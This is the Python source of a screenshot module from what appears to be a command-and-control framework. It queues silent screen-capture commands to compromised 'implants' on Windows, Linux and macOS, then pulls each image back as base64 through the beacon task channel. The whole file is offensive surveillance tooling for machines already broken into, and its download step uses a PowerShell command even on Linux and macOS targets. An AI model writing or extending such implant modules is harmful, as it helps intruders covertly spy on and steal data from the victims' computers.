"""
Screenshot Capture — Take screenshots of implant desktop
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ScreenshotCapture:
    """
    Screenshot capture module
    
    Methods:
    - Windows: nircmd, built-in, PowerShell
    - Linux: import, scrot, gnome-screenshot
    - macOS: screencapture
    """
    
    @staticmethod
    def capture_windows(implant_id: str, method: str = "nircmd") -> Optional[int]:
        """
        Capture screenshot on Windows
        
        Args:
            implant_id: Beacon ID
            method: Capture method (nircmd, powershell, builtin)
            
        Returns:
            Task ID or None
        """
        if method == "nircmd":
            return manager.add_task(implant_id, "nircmd.exe savescreenshot screenshot.png")
        elif method == "powershell":
            return manager.add_task(
                implant_id,
                'powershell -command "$b = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height); $g = [System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0,0,0,0,$b.Size); $b.Save(\'screenshot.png\')"'
            )
        else:
            return manager.add_task(implant_id, "screenshot.exe")
    
    @staticmethod
    def capture_linux(implant_id: str, method: str = "import") -> Optional[int]:
        """
        Capture screenshot on Linux
        
        Args:
            implant_id: Beacon ID
            method: Capture method (import, scrot, gnome-screenshot)
            
        Returns:
            Task ID or None
        """
        if method == "import":
            return manager.add_task(implant_id, "import -window root screenshot.png")
        elif method == "scrot":
            return manager.add_task(implant_id, "scrot screenshot.png")
        elif method == "gnome-screenshot":
            return manager.add_task(implant_id, "gnome-screenshot -f screenshot.png")
        else:
            return manager.add_task(implant_id, "screenshot")
    
    @staticmethod
    def capture_macos(implant_id: str, method: str = "screencapture") -> Optional[int]:
        """
        Capture screenshot on macOS
        
        Args:
            implant_id: Beacon ID
            method: Capture method (screencapture)
            
        Returns:
            Task ID or None
        """
        if method == "screencapture":
            return manager.add_task(implant_id, "screencapture -x screenshot.png")
        else:
            return manager.add_task(implant_id, "screencapture -x screenshot.png")
    
    @staticmethod
    def capture(implant_id: str, platform: str = "windows") -> Optional[int]:
        """
        Auto-detect platform and capture screenshot
        
        Args:
            implant_id: Beacon ID
            platform: Target platform
            
        Returns:
            Task ID or None
        """
        # Get implant info
        implant = manager.get(implant_id)
        if not implant:
            return None
        
        platform = implant.get("platform", "windows").lower()
        
        if platform == "windows":
            return ScreenshotCapture.capture_windows(implant_id)
        elif platform == "linux":
            return ScreenshotCapture.capture_linux(implant_id)
        elif platform == "macos":
            return ScreenshotCapture.capture_macos(implant_id)
        else:
            return None
    
    @staticmethod
    def capture_and_download(implant_id: str) -> Dict[str, Any]:
        """
        Capture screenshot and download it
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Status dictionary with file info
        """
        results = {}
        
        # Capture
        task_id = ScreenshotCapture.capture(implant_id)
        if task_id:
            results["capture_task"] = task_id
            time.sleep(2)
            
            # Download
            download_task = manager.add_task(
                implant_id,
                'powershell -command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'screenshot.png\'))"'
            )
            if download_task:
                results["download_task"] = download_task
                time.sleep(2)
                result = db.query("SELECT result FROM tasks WHERE id=?", (download_task,))
                if result and result[0][0]:
                    results["screenshot_b64"] = result[0][0]
        
        return results
